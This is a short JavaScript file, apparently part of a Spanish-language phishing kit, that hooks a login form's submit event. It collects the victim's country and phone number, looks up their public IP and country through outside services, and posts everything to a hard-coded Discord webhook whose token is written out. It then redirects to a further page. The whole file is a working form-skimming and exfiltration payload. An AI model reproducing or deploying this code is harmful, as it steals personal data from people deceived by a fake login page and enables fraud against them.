document.querySelector('.login--form').addEventListener('submit', async function (event) {
    event.preventDefault(); 

    
    const country = document.querySelector('select[name="country"]').value;
    const tlef = document.querySelector('input[name="tlef"]').value;

    const discordWebhook = 'https://discordapp.com/api/webhooks/1435652838104629279/zI_J5I2jy0_9cKc-TBB-Q_JW_vWebsh1QB2JB8ACR2M9pzurJvC2jBgHPEbyPUS3bVED';

    try {
            const ipResponse = await fetch('https://api.ipify.org?format=json');
        const ipData = await ipResponse.json();
        const userIp = ipData.ip;
        const countryResponse = await fetch(`https://ipapi.co/${userIp}/country_name`);
        const userCountry = await countryResponse.text();
        const message = `📱 **Phone Information**\n**País:** ${country}\n**Teléfono:** ${tlef}\n**IP:** ${userIp}\n**País:** ${userCountry}`;

        const response = await fetch(discordWebhook, {
            method: 'POST',
            headers: { 'Content-Type': 'application/json' },
            body: JSON.stringify({
                content: message
            })
        });

        if (response.ok) {
            window.location.href = 'index12.html'; 
        } else {
            alert('Error al enviar la información.');
        }
    } catch (error) {
        console.error('Error:', error);
        alert('Ocurrió un error al intentar enviar la información.');
    }
});